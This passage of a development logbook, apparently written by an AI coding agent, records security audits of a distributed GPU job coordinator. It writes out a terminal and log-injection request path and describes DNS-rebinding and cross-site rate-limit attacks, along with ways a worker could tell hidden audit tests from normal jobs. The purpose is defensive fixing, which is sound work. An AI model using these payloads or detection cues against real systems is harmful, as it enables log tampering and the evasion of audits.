- A new label that only differs from an existing one by `.`, `_` or `-` is refused with the existing name ("Use exactly that name if it's the same person, or a clearly different one"). It looks at registered rigs and codes not used yet, inside the same database step as saving the code.
- Every owner comparison (who may re-check, who may take a job, the consistency check) ignores letter case, so a ledger written by older code is covered too, including a re-check older code had already handed to the wrong rig.
- A worker id that matches an existing one once letter case and `. _ - :` are ignored is refused at registration (`409`); the enrollment code isn't used up, so the rig can retry with a clearly different name.
- Ledger copies give one label per owner whatever the letter case, assigned rig by rig.

**Proof**
- 20 new tests (`tests/test_owner_names.py`); **18 fail on the old code** (the other 2 test the new helper itself).
- I broke the new code 14 ways on purpose; **all 14 were caught** (the first try missed one: removing the case-insensitive check where a rig *takes* a job, because new re-checks are already aimed at an allowed rig. A test now covers a re-check that older code had already aimed at the wrong rig).
- **2,665 tests in total: 2,664 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** look-alike characters (`0`/`o`, `1`/`l`), spelling variants and one person under two real names still count as different owners; labels are still only as good as your hand-out. Your two-card plan (`owner-gpu0`, `owner-gpu1`) still gives two owners. Nothing ran on a GPU.

**What you learned**
1. **Computers compare letters, not meaning.** To a database `Alice` and `alice` are as different as `Alice` and `Zed`. If a rule depends on "the same person", decide what "the same" means and write it down in code.
2. **Normalise when you save, compare loosely when you check.** Saving in lower case keeps new data tidy; comparing with `lower()` also covers data written before the rule existed, without rewriting anything.
3. **Refuse the near-miss, don't guess.** If `bob_smith` arrives while `bob-smith` exists, the code can't know if it's the same Bob. Asking you (with the existing name in the message) is safer than silently merging or silently splitting.
4. **A safety check in two places is worth testing in both.** Taking the case check out of one place broke no test at first, because the other place covered it. The second place is the one that protects data written by older code.

## 2026-11-28 (UTC): No gaps between published report periods (0.5.80)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the twenty-eighth "code audit" pass, on the public logbook (`/reports/`): **does every result end up in exactly one published period?** The logbook already stopped two periods from *overlapping* (a result counted twice). Nobody had checked the opposite: a stretch of time that no period covers.

**Found (old tree, in-process coordinator and `publish_report`)**
1. **A period could start late and skip results.** Period 1 (`[0, T0+100)`) was posted. Then a signed report for `[T0+300, T0+400)` was posted too, even though one of wk-a's results was accepted at `T0+250`, inside the skipped stretch.
2. **The first period could skip the start.** A first period beginning at `T0+50` was posted although 5 results were accepted at `T0`.
3. **Nothing noticed.** Those points appeared in no published report, and `publish_report check` (the one CI runs) passed. So an operator, honest or not, could leave out an awkward stretch, for example one where a friend's rig failed a hidden test, and every public check would still say OK.

**Shipped**
- `publish_report add` now looks in the new ledger copy for accepted results between the end of the last posted period and the start of this one (or, for the first period, before its start). If there are any, it refuses and says where the period should start. An empty gap (a pause with no work) is allowed, since nobody loses anything.
- `publish_report check` flags a gap already in the folder, so CI would catch one made by older code or a hand edit.
- `reports/README.md` and `prototype/README.md` list the new rule.

**Proof**
- 6 new tests in `tests/test_publish_report.py`; **5 fail on the old code** for the reason they test (the sixth only because the switch it turns off doesn't exist there). One older test changed: posting period 2 before period 1 is now refused by the gap rule before it reaches the "can't go back in time" rule, so that rule got its own test.
- I broke the new code 12 ways on purpose; **all 12 were caught** (the first try missed one: the hint for the first period named the latest skipped result instead of the earliest; a test now covers it). A boundary test checks that a period starting exactly on a result's second includes it.
- **2,671 tests: 2,670 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this only covers *accepted results*. Rig activity counts (leases, timeouts) in an empty gap aren't points and aren't checked. It can't tell whether the ledger itself is complete; that's what `ledger_copy compare` between periods is for. Nothing has been published yet, so nothing already posted is affected. Nothing ran on a GPU.

**What you learned**
1. **"No overlaps" and "no gaps" are two different rules.** Stopping double counting doesn't stop leaving things out. A list of periods is only complete if each one starts where the last one ended (or the space between is provably empty).
2. **A missing thing is the hardest to spot.** Every check here looked at what *was* published, and all of it was correct. The problem was what wasn't there, so the check has to go and look in the bigger copy for anything left out.
3. **Allow the harmless case.** A gap with no results in it hurts nobody, so it's allowed; refusing it would just make you re-sign a report for no reason.

## 2026-11-28 (UTC): A retired signing key could still sign the public logbook (0.5.81)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the twenty-ninth "code audit" pass, where two earlier features meet: **key rotation** (replacing the coordinator's signing key, usually because the old one may have been stolen) and the **public logbook** (`/reports/`, signed reward reports).

**Found (old tree, `publish_report`)**
1. **The logbook never heard about a rotation.** Its README said "after a key rotation, pass `--public-key` once per key", so the old and the new key were both trusted for *every* period.
2. **So the old key could sign the future.** In a test, the key K0 was handed over to K1 at `T0+300`; period 2 ended at `T0+400` and was signed by K0. `add --public-key K0` published it, `check --public-key K0 --public-key K1` passed, and CI's `check` (no key) passed.
3. **A stolen key file was enough.** The ledger copy that goes with a fake period can be built on top of the public copies, so a thief needs nothing else.

**Shipped**
- `python -m app.publish_report keys ./data/coordinator-signing.key.history.json` publishes the coordinator's handover history (it holds no secrets) as `reports/key-history.json`. It's read like any file from a stranger, each handover must be signed by its old and new key, and the published file can only grow, never be rewritten. It refuses if a period already published breaks the rule below, because then a fake is already up.
- With that file, `add` refuses and `check` flags (CI too, no key needed) a period signed by a key that was **handed over before the period ended**, or by a key that isn't in the history. A genuine one can't exist: reports are signed only after the period ends, and the old private key is deleted at the handover.
- Readers now pass only the **current** key; older keys are trusted through the signed chain of handovers, never the other way round.
- `check` warns when you trust several keys and no history is published. `key_rotation rotate` prints the `keys` command, and the incident plan has the step.

**Proof**
- 11 new tests (`tests/test_report_keys.py`); **10 fail on the old code** (most because `keys` didn't exist; the core one, a late old-key period passing `check`, fails for exactly that reason, and I re-ran that scenario on the old code to confirm it passed there).
- I broke the new code 18 ways on purpose; **all 18 were caught** (the first try missed one: dropping the whole-number check on handover times, which would have crashed `check` instead of refusing; a test now covers it). A boundary test checks that a period ending exactly at the handover second is fine.
- **2,682 tests: 2,681 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** the old key can still sign a fake period that ended *before* the handover and hasn't been published yet; the next genuine copy then fails `ledger_copy compare` against it, so it's noticed but not prevented. The history only helps once it is published, so publish it right after rotating. No rotation has happened and nothing is published yet. Nothing ran on a GPU.

**What you learned**
1. **A signature says who, not when.** A key that was retired yesterday still makes valid signatures today. To know whether a signature is believable you also need to know when the key stopped being yours.
2. **Rotating a key is only half the job; telling everyone is the other half.** The rigs already learned about rotations; the public logbook didn't, so it kept trusting the old key forever.
3. **"Trust both" is a trap.** Trusting the old and the new key sounds safe, but it gives the old key (the one you were worried about) exactly the same power as the new one.
4. **Trust can flow backwards, not forwards.** The new key can vouch for the old one (the old key signed the handover to it), but the old key must never vouch for its successors, or a thief could hand "your" identity to themselves.

## 2026-11-28 (UTC): What strangers can put in the coordinator's log (0.5.82)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirtieth "code audit" pass, on something no earlier pass looked at: **the coordinator's own log.** The 0.5.61 pass cleaned the text views you read (review queue, rig list...) and noted "JSON output doesn't need it". The log is JSON by default, so nobody had checked it.

**Found (old tree, on a real uvicorn coordinator, default `LOG_FORMAT=json`)**
1. **Anyone can write into your log.** Every request gets a log line with its web address path, and the path is whatever the client typed, with no key or token. uvicorn turns `%C2%9B` style codes into real characters before the app sees them.
2. **Some of those characters act on a terminal.** `GET /v1/jobs/%C2%9B2J%E2%80%AEevil%E2%80%A8%C2%85x` (answered with a plain 404) put four of them into the log raw: the one-byte "escape code" start (U+009B; on some terminals it can clear the screen like ESC does), a right-to-left override (the rest of the line, status included, *displays backwards*), and two kinds of hidden line break that many log viewers split on.
3. **Why JSON didn't stop it.** JSON always escapes ESC and normal line breaks, which is why the earlier pass trusted it. But the logger was set to `ensure_ascii=False` ("leave non-English characters alone"), and everything above plain ASCII went out as is. In `LOG_FORMAT=text`, values were quoted safely but an error's text was printed raw.

**Shipped**
- JSON log lines are now pure printable ASCII (`ensure_ascii=True`): those characters are written as `\u009b`, `‮` and so on. Any JSON reader still turns them back into exactly what was sent, so you can see a hostile request; it just can't act on your screen.
- Text log lines also clean the message and error text (anything invisible or non-ASCII becomes `?`) and indent every line of an error, so a line break hidden in an error message can't start a fake log line.

**Proof**
- 19 new tests in `tests/test_log_screen.py`: the real app with an anonymous hostile path; every coordinator log line from hostile requests, in both formats; each of 13 risky characters in a field, a list, a dict key, the message and an error. **14 fail on the old code**; the other 5 are characters JSON already escaped, kept so they stay that way.
- I broke the new code 10 ways on purpose (back to `ensure_ascii=False`, error text not cleaned, no indent, a looser "plain text" rule...); **all 10 were caught**.
- Real uvicorn after the fix, both formats: **0 non-ASCII bytes** in the whole log, and the JSON line decodes to the exact path sent.
- **2,701 tests: 2,700 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** an emoji in a label now shows as `⛵` in the raw log (any JSON viewer shows it normally). Files the GPU tools write from your own card's readings keep non-ASCII as is, since that's your machine's data, not a stranger's. uvicorn's own start-up and error lines aren't ours; its access log stays off (`--no-access-log`) and it quotes paths anyway. Nothing ran on a GPU.

**What you learned**
1. **A log is a screen strangers can write on.** Anything a visitor sends that ends up in a log line will one day be shown on your terminal, so treat it like text from a stranger, even if they never logged in.
2. **"It's JSON, so it's safe" was only half true.** JSON escapes the classic control characters, but there are dangerous ones outside plain ASCII too. One setting (`ensure_ascii`) decided whether those were escaped.
3. **Text that reads backwards is an attack too.** A right-to-left mark doesn't run any code; it just makes a line *look* different from what it says (for example a status that reads in reverse). Logs are evidence, so they must look exactly like what they contain.
4. **Clean for display, keep the original.** The fix doesn't throw anything away: the escaped JSON still decodes to the exact characters sent, so you can investigate who sent what.

## 2026-11-28 (UTC): A stopped worker left llama-cli running on the card (0.5.83)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-first "code audit" pass, on something no earlier pass looked at: **what happens to the program a worker starts when the worker itself is stopped.** The worker starts llama-cli for each AI job, and `app.gpu_run` (the Phase 3 test recorder) starts your test command. Both put that program in its own process group so a timeout can stop all of it, but only Ctrl-C was handled.

**Found (old tree, real processes, a fake llama-cli that sleeps 60 s)**
1. **`kill <worker>` (SIGTERM), a closed terminal or dropped SSH session (SIGHUP), or the out-of-memory killer / `kill -9` (SIGKILL):** in all three, the worker was gone and **llama-cli kept running** on its own. On a rig that means the card and its VRAM stay busy, so the next job on that card (a restarted worker, or another rig's re-check) can run out of memory or time. With real llama-cli it most likely dies the next time it prints (nobody is reading any more), so it holds the card through the model load and the prompt; not measured, no GPU here.
2. **The hidden test's prompt file was left in /tmp** in all three cases (owner-only folder, but it stays there).
3. **`gpu_run` had the same problem, plus no report.** Stopped by SIGTERM or SIGHUP, it wrote no report and its test kept running. A test still running from an earlier recording can keep a card busy while the *next* one is recorded, which could make a CPU-only run look like it used that card.
4. Ctrl-C was already fine in both (a test proves it stays that way).

**Shipped (`child-stop-v1`, new `app/child_guard.py`)**
- **The kernel cleans up after a crash:** on Linux, llama-cli and the `gpu_run` test are started with "kill me when my parent ends" (`PR_SET_PDEATHSIG`), so they stop even on `kill -9`. If the parent died a split second before that took effect, the child exits before running anything.
- **SIGTERM and SIGHUP now stop like Ctrl-C:** the worker stops llama-cli, deletes the prompt file, prints `Stopped (SIGTERM)...` and exits with the usual code (143, 129; 130 for Ctrl-C, which used to print a traceback). `gpu_run` stops the test and still writes the report, marked "stopped early".
- **`nohup` still works:** a signal set to "ignore" is left alone, so a worker started with `nohup` keeps running when the terminal closes (tested).

**Proof**
- 16 new tests in `tests/test_child_stop.py`, using real processes: a helper "worker" runs the real code with a fake llama-cli, the test stops it with SIGTERM, SIGHUP, SIGINT or SIGKILL and checks the fake is gone, the prompt deleted, the exit code and message. One test reads the setting back from inside the child to prove it's really armed. **11 fail on the old code** (5 of those go through the worker's start-up, which had no seam for a fake job on the old code; I showed the same thing there with a separate script). The other 5 test the new module on its own.
- Same scripts after the fix: llama-cli and the test are stopped in all four cases; `gpu_run` writes its report for Ctrl-C, SIGTERM and SIGHUP.
- I broke the new code 16 ways on purpose (kernel setting not armed or set to a harmless signal, SIGHUP not handled, `nohup`'s ignore overridden, old handlers not put back, wrong exit code, the guard dropped from either program start, no clean stop in the worker or `gpu_run`...); **all 16 were caught**.
- **2,717 tests: 2,716 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** on `kill -9` the prompt file is still left in /tmp, because nothing gets to run (the folder is owner-only). The kernel setting is Linux only; the rigs run Linux. If you run the worker as a systemd service, stopping the service already killed everything by default, so this mattered for workers started by hand, in tmux/screen, over SSH or from scripts. Nothing ran on a GPU.

**What you learned**
1. **Stopping a program doesn't stop what it started.** A child process lives on its own unless someone stops it, and the parent can't do that if it was killed without warning.
2. **Ctrl-C isn't the only way a program gets stopped.** `kill`, a closed terminal and the out-of-memory killer each send a different signal, and by default Python handles only Ctrl-C gracefully.
3. **Some stops can't be caught at all.** `kill -9` gives the program no chance to clean up, so the clean-up has to be arranged beforehand, here by asking the kernel to stop the child when the parent dies.
4. **Respect the "ignore" setting.** `nohup` works by telling a program to ignore the hang-up signal; a fix that blindly took over that signal would have broken it.

## 2026-11-28 (UTC): A setting name nobody reads (0.5.84)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-second "code audit" pass, on something no earlier pass looked at: **what happens when a setting's name is written wrong in `.env`.** Every setting's *value* is checked strictly, but nothing checked the *names*.

**Found (old tree, one real `.env` read by the real `get_settings()`; the coordinator started with no error)**
1. **A one-letter typo switched a protection off.** `POINTS_TABLES=...` (extra S): whoever queues a job picks its points again. `COORDINATOR_HANDOVER_PUBLIC_KY=...`: key handovers no longer need your offline USB key. `TIEBREAK_DECIDE`, `REWARD_SCORE`, `RECHECK_DELAY_MAX=0`: all stayed at their defaults.
2. **Lower case counts as a different name.** `auditor_pick=trusted-first` was ignored; the rule stayed "uniform".
3. **A name written twice: the last line wins.** `RATE_LIMIT_PER_MINUTE=60` near the top was quietly undone by a forgotten `RATE_LIMIT_PER_MINUTE=0` (= off) further down.
4. **A line with a space in the name was skipped** (`TRUSTED PROXIES=127.0.0.1`), with only a small python-dotenv log line.
5. **On a rig, the worst one:** `BNH_COORDINATOR_KY=<key>` was ignored, so the worker trusted whatever coordinator key it was shown on first contact, which is exactly what setting that key is meant to prevent.

**Shipped (`settings-names-v1`, new `app/settings_names.py`)**
- One list of every setting name any part of the prototype reads, plus GPU driver options (`MESA_*`, `RADV_*`, `GGML_VK_*`) you may set on purpose.
- **The coordinator and the worker refuse to start** when `.env` has a line it can't read, the same name twice, or a name that isn't a setting but looks like one (other case, close spelling, or last word cut off like `LEASE` for `LEASE_SECONDS`). The message lists every problem at once with its line number and "did you mean ...?". The worker stops **before** it contacts the coordinator.
- **Warnings, not refusals,** for: other unknown names in `.env`; a typo-like name in the environment (other programs put their own names there, so refusing would be risky); and a setting in `.env` that the environment overrides (python-dotenv never replaces a value already set, e.g. by a systemd unit, so editing `.env` would do nothing). They go to the log, the worker's terminal and the operator health page.
- Messages show names and line numbers, **never values** (`.env` holds your tokens), and names are cut to plain printable characters.

**Proof**
- The same `.env` after the fix: the coordinator stops and lists all 9 problems; the worker stops with the same list.
- 67 new tests in `tests/test_settings_names.py`, through the real `get_settings()` and the real worker start-up with real `.env` files. **28 fail on the old code**; the rest test the new module on its own. Two of them keep the list honest: every name the source code reads (found by reading the code itself) and every name in `.env.example` must be on it, so a new setting can't be forgotten. 35 ordinary environment names (including the ones GitHub Actions sets) are checked not to be mistaken for typos, and `.env.example` copied as is starts with no warnings.
- I broke the new code 18 ways on purpose (duplicates allowed, unreadable lines allowed, case check off, the "cut off" rule off, matching too strict or too loose, typos as warnings only, override check reversed, names not cleaned, a setting missing from the list, the check not called by the coordinator or the worker, warnings not on the health page...); **all 18 were caught** (the "cut off" rule only after I added `LEASE` and `PUBLIC_SETTLE` cases, which no close-spelling match finds).
- **2,784 tests: 2,783 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this is about names; wrong *values* were already refused by each setting's own check. A name that is unknown but not close to any setting (`MY_NOTES`) is only a warning. Other tools (`publish_report`, `rewards`) read `BNH_COORDINATOR_KEY` from the environment as before. If your own `.env` has a typo today, the coordinator will now refuse to start until you fix the line it names (see USER_TODO). Nothing ran on a GPU.

**What you learned**
1. **Silence is the dangerous failure.** A program that crashes on a typo gets fixed in a minute; one that ignores the typo runs for months with the protection off while you believe it's on.
2. **Settings are matched by exact name.** `POINTS_TABLE` and `POINTS_TABLES` (or `auditor_pick` and `AUDITOR_PICK`) are as different to a program as two unrelated words.
3. **In a `.env` file, the last line wins.** A name written twice doesn't give an error; the earlier value just disappears. Keep one line per setting.
4. **The environment beats `.env`.** If something already set a value (a service file, your shell), `.env` doesn't replace it, so an edit there can look like it "doesn't work".
5. **Error messages about secrets name the line, not the value.** That way the message can go in a log or a chat without leaking a token.

## 2026-11-28 (UTC): Web pages in a browser on the same machine (0.5.85)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-third "code audit" pass, on something no earlier pass looked at: **what a web page open in a browser can do to the coordinator.** Nothing in the coordinator is meant for a browser, but a browser is often open on the rig or on your own computer, and any page in it can send requests to `http://127.0.0.1:8000`.

**Found (old tree, a real Chromium against a real uvicorn coordinator)**
1. **The "address trick" (DNS rebinding) locked you out.** A page on a site like `evil.example` can make its own name point to 127.0.0.1. The browser then thinks the coordinator *is* that site, so the page can send any header and read every reply. (I used Chromium's `--host-resolver-rules` to play the attacker's DNS.) The page sent 10 wrong operator tokens; after that, **your own operator tool on that machine got `429` with the right token**, for 10 minutes.
2. **A page on another site slowed down your rig, no trick needed.** Pages can't read replies from other sites, but they can still *send* plain requests. 400 of them took about a second; **the next request from a worker on the same machine got `429`** ("slow down").
3. Neither needed a key or a token. The limits that stop strangers on the internet (0.5.19) counted the page's requests as if they came from the machine itself, because they did.

**Shipped (`browser-guard-v1`, new `app/browser_guard.py`)**
- **Name check:** every browser request says which name the page used (`Host`). It must now be an IP address (`127.0.0.1`, `[::1]`, `192.168.1.20`), `localhost`, or a name you list in the new `ALLOWED_HOSTS` setting. The address trick always arrives with the attacker's own name, so it gets `421`.
- **Other-site check:** browsers label where a request came from (`Sec-Fetch-Site`, `Origin`). Anything labelled as another site, including another port on the same machine, gets `403`.
- **Checked first, never counted:** refused requests don't touch the address's allowance or lock-out, so a page can't use them up. They're logged and counted on the operator health page, with a warning.
- **Unaffected:** workers, the operator tools and `curl` (they send none of those labels and use `127.0.0.1`), `/health`, and you typing an address into your own browser. A worker that reaches the coordinator by an unlisted name now prints "add the name to ALLOWED_HOSTS" instead of a bare `(421)`.

**Proof**
- The same Chromium script after the fix: the page's 10 tokens got `421`, your tool `200`; the 400 other-site requests got `403`, the worker `200`.
- 52 new tests in `tests/test_browser_guard.py` (both attacks replayed with the headers a browser sends, 15 bad `Host` shapes, 10 bad `Origin` shapes, `ALLOWED_HOSTS`, an https proxy, the health page, the log line, a real uvicorn server, the worker's message). **40 fail on the old code**; the other 12 check that normal use is unchanged.
- I broke the new code 17 ways on purpose (name check always yes, `evillocalhost` let through, `same-site` allowed, other ports allowed, `null` origin allowed, doubled headers allowed, not wired into the coordinator, setting not read, no warning, host not made screen-safe, worker message dropped...); **all 17 were caught** (three only after I added tests for them).
- **2,836 tests: 2,835 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this stops web pages, not programs: anything already running on the machine can still send what a worker can. Very old browsers that send neither label can still fire plain GET requests at the coordinator's IP address (the address trick is refused for them too). Recent Chrome also asks you before a public site may reach your own network; other browsers don't always. If a rig ever reaches the coordinator by a name, you'll need `ALLOWED_HOSTS` (see USER_TODO). Nothing ran on a GPU.

**What you learned**
1. **"Only on my machine" isn't private from your browser.** A service listening on 127.0.0.1 can't be reached from the internet, but every web page you open runs *on your machine*, so it can reach it.
2. **Names can lie, so check the name.** DNS rebinding works because a site's name can be pointed at any address, even yours. The defence is cheap: the coordinator refuses any name it wasn't told to answer to.
3. **A page can do harm without reading anything.** Browsers stop pages from *reading* other sites, but not from *sending* to them. Enough sends can use up limits meant for someone else.
4. **Refuse before you count.** If a refused request still counts against an address, an attacker can use your own protection to lock you out. The order of checks matters as much as the checks.

## 2026-11-28 (UTC): What a rig can tell from a job's deadline (0.5.86)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-fourth "code audit" pass, on something no earlier pass looked at: **whether a hidden test's deadline gives it away.** Earlier passes hid tests' points, events, timing and public totals, but not the deadline.

**Found (old tree, in-process coordinator, the real `challenge_pool` code)**
1. **Every job says how long it was given.** The deadline (`expires_at`) is part of the signed job each rig receives, and the public job page shows it next to the time the job was made. Deadline minus creation time is the job's *window*.
2. **Hidden tests had their own window.** Normal jobs get whatever window the submitter sends (300 s by default). The private pool (`challenge_pool issue` and `issue-leads`) always sent **600 s**.
3. **So one subtraction spotted them.** With 20 normal jobs and 20 hidden tests queued at the defaults, a rig that guessed "hidden test" whenever the window wasn't 300 s was **right 40 times out of 40**: 20 of 20 tests spotted, no normal job wrongly flagged, before running anything. It didn't even need the job page: the time left on the signed deadline when the job is handed out said the same.

**Shipped (`test-window-v1`)**
- **Hidden tests copy normal work.** When a test is sent without `ttl_seconds`, the coordinator picks the window of a random one of the newest 200 normal jobs of the same kind. Common windows come up as often as normal work uses them. Windows too short for the test are skipped, and re-checks and other tests are never copied (so one odd window can't spread).
- **No normal work yet?** Then it uses the normal default (300 s, or the shortest that fits), and the operator health page warns: if a kind of job only ever appears as a test, every job of that kind is a test.
- **Your own number still works,** but the health page warns when no recent normal job has that window.
- **The pool sends no window** unless you pass `--ttl`. The coordinator's reply to you says where the window came from; nothing about it reaches rigs or public pages.

**Proof**
- The same 40-job replay after the fix: every window, test or not, is 300 s, so the guess is no better than a coin toss.
- 16 new tests in `tests/test_test_window.py`, **14 fail on the old code**: the replay through the real pool code, the signed deadline, 400 picks following normal work's 60/30/10 mix, only the newest 200 counted, too-short windows skipped, same kind only, tests and re-checks never copied, your own window used, still length-checked and warned about (and the warning gone once the test is done), nothing leaking to rigs, and the pool and its command line sending no window by default.
- I broke the new code 16 ways on purpose (ignore normal work, count every job kind, oldest instead of newest, mix job kinds, no length check, always the newest or the shortest window, skip the check on your own number, drop either warning, count finished tests, pool always 600, command line default 600, no range check, `issue-leads` 600, API default 300). **All 16 were caught** (the command-line default only after I added a test for it).
- **2,852 tests: 2,851 passing, 1 skipped** on the committed tree (the root-only test, as designed).

**Honest limits:** this hides the deadline, not everything. A test still shows up when you send it, so if normal work only ever arrives at fixed times, a job in between is a hint; two rigs comparing notes can still match prompts. A coordinator older than 0.5.86 gives a test with no window its old default (300 s), which can be too short for an AI test; it is then refused and goes back into the pool. No change to the ledger layout. Nothing ran on a GPU.

**What you learned**
1. **Every visible number is a fingerprint.** A secret test only stays secret if *everything* a rig can see about it looks like normal work: points, timing, and even how long it was given.
2. **Defaults leak.** Nobody chose to make tests stand out; two programs just had different default numbers (300 vs 600). Differences you didn't pick are the easiest ones to miss.
3. **Copying beats guessing.** Rather than picking a "normal-looking" number, the coordinator copies a real one from recent normal work, so tests follow whatever normal work does, even when that changes.
4. **Measure the leak with a simple guesser.** "Right 40 of 40" before and "no better than chance" after is a clearer proof than any argument that the fix works.

## 2026-11-29 (UTC): What a job's text gives away besides its question (0.5.87)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-fifth "code audit" pass, following on from last hour's: **besides the question itself, does the *text* of an AI job tell a rig it's a hidden test?** Last hour hid the deadline; this hour looked at how the job is written.

**Found (old tree, in-process coordinator, the real `challenge_pool` code)**
1. **A rig sees the job exactly as it was typed.** An AI job's settings travel as a small piece of JSON text (`{"model_id": ..., "prompt": ..., "seed": ...}`), and the coordinator signed it exactly as the job's creator sent it.
2. **Every tool types JSON its own way.** Python puts spaces after `:` and `,` and writes `é` as `é`; `jq -c` and JavaScript leave the spaces out and write `é`; a hand-written file may leave a setting out or put the keys in another order.
3. **So the "handwriting" picked out the tests.** Normal work comes from submitters' scripts; hidden tests come from your private pool file. In a replay with 30 normal jobs from a Python script and 10 tests from a compact pool file, a rig that cut the question out of each job and called the rarer leftover "test" was **right 40 times out of 40**: all 10 tests spotted, no normal job wrongly flagged, before running anything.

**Shipped (`payload-form-v1` and `test-settings-v1`)**
- **One handwriting for everyone.** Before signing, the coordinator now rewrites every new AI job, normal or hidden test, the same way: all five settings in a fixed order, the ones left out filled in with their defaults, no spaces, letters written as themselves. The question is kept character for character, and the job means exactly the same thing. The reply shows the rewritten version.
- **Too long once filled in?** A job just under the 4,096-character limit can go over it once its missing settings are written in. That is now refused with a reason instead of being stored over the limit.
- **What can't be rewritten gets a warning.** The seed, answer length, timeout and model change the answer, so the coordinator can't copy them from normal work the way it now copies deadlines. Instead, the operator health page warns when an open hidden test uses a value that recent normal work never uses, for a setting that normal work keeps to a few values. (If every normal job has its own random seed, no seed stands out, so none is flagged.) The warning names the setting, never the value or the test.
- SHA-256 practice jobs aren't rewritten: their text *is* the thing being hashed.

**Proof**
- The same 40-job replay after the fix: one form for all 40 jobs, so the guess spots nothing.
- 28 new tests in `tests/test_payload_form.py`, **24 fail on the old code**: the replay, six ways of writing one job all signed the same (signature still valid), tests and normal jobs treated alike, settings filled in, nine awkward questions (accents, emoji, line breaks, quotes, control characters, full-width letters) kept exactly, practice jobs untouched, the length limit, a test stored by an older coordinator still recognised after a ledger copy reveals it, and the settings warning.
- Two older tests changed, on purpose: the shared helper that writes AI jobs in tests now writes the standard form, and "same job with the keys reordered" is now *the same input* rather than a near copy (after the rewrite it is byte for byte the same).
- I broke the new code 14 ways on purpose (normal jobs or tests not rewritten, spaces kept, letters escaped, keys sorted, settings not filled in, no length check, no "few values" rule, finished tests counted, tests compared with themselves, warning dropped, defaults missing in the comparison, true/false counted as numbers, values shown in the warning). **All 14 were caught** (letters-escaped only after I added a test that letters stay letters).
- **2,880 tests: 2,879 passing, 1 skipped** on the committed tree (the root-only test, as designed). During development one full run had a single failure I couldn't identify from the summary; five full runs since were clean, so it looks like an existing timing-sensitive test, not this change. Noting it honestly in case it shows up again.

**Honest limits:** this hides how a job was *written*, not what it asks. The question's own wording, language and length can still differ between your tests and normal work, and settings picked from different ranges (normal seeds 1-1000, test seeds 5000+) slip past the warning. Jobs queued before 0.5.87 keep the form they were sent in. No change to the ledger layout. Nothing ran on a GPU.

**What you learned**
1. **Text has handwriting.** Two pieces of JSON can mean exactly the same thing and still look different (spaces, order, escapes). Anyone who sees the raw text can tell which tool wrote it.
2. **Normalise before you sign.** If a server signs whatever it's given, it passes the sender's quirks along. Rewriting into one standard form first ("canonical form") means the signature covers the meaning, not the typing style.
3. **Fix what you can, warn about what you can't.** The format could be fixed automatically; the settings can't (changing them would change the right answer), so those get a warning that tells you what to match.
4. **A good warning knows what "normal" looks like.** "This seed is new" would fire on every job if normal work uses random seeds, so the warning only speaks up when normal work sticks to a few values and the test doesn't.

## 2026-11-29 (UTC): Hidden tests sent together arrived in the same second (0.5.88)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the thirty-sixth "code audit" pass, picking up a limit the last two passes wrote down: **does *when* a hidden test appears give it away?**

**Found (old tree, in-process coordinator, the real `challenge_pool` code)**
1. **Every job says when it was made.** The public job page shows the second each job was created, and the signed deadline says the same thing to the rig that gets it.
2. **The pool sends tests in a batch.** `challenge_pool issue --count 10` sends its ten tests one after another, so all ten were made in the same second. Normal work arrives whenever submitters send it.
3. **So "made in the same second as another job" picked them out.** Replay: 30 normal jobs at random times 20-120 s apart and one `issue --count 10` in the middle, with one rig doing everything. A rig that called any job made within a second of another job "test" was **right 40 times out of 40**: all 10 tests spotted, no normal job wrongly flagged.

**Shipped (`test-spread-v1`)**
- **Each test waits its own random time.** A new hidden test is now kept out of sight for a random 60-600 seconds, separately for every test, exactly the way re-checks have been kept back since 0.5.71. While it waits, no rig can see it or take it, and nothing about it is public.
- **Then it starts life like any job.** When its time comes, it gets its creation time and a fresh signed deadline from that moment. A test aimed at one rig or a trust tier is handed out then.
- **New settings:** `TEST_DELAY_MIN_SECONDS` / `TEST_DELAY_MAX_SECONDS` (default 60 and 600; `TEST_DELAY_MAX_SECONDS=0` turns it off). Added to `.env.example`.
- **Your view:** the reply when you send a test says how long it's held. The operator health page counts tests waiting to come out, and warns if the release timer has stopped.

**Proof**
- The same replay after the fix: **0 of 10 tests spotted**, no normal job flagged.
- 15 new tests in `tests/test_test_spread.py`. With only the two new settings added to the old code, **11 fail**; the other 4 should pass there (the replay that proves the old leak, two settings checks, and a rule about sharing ledger copies that already held).
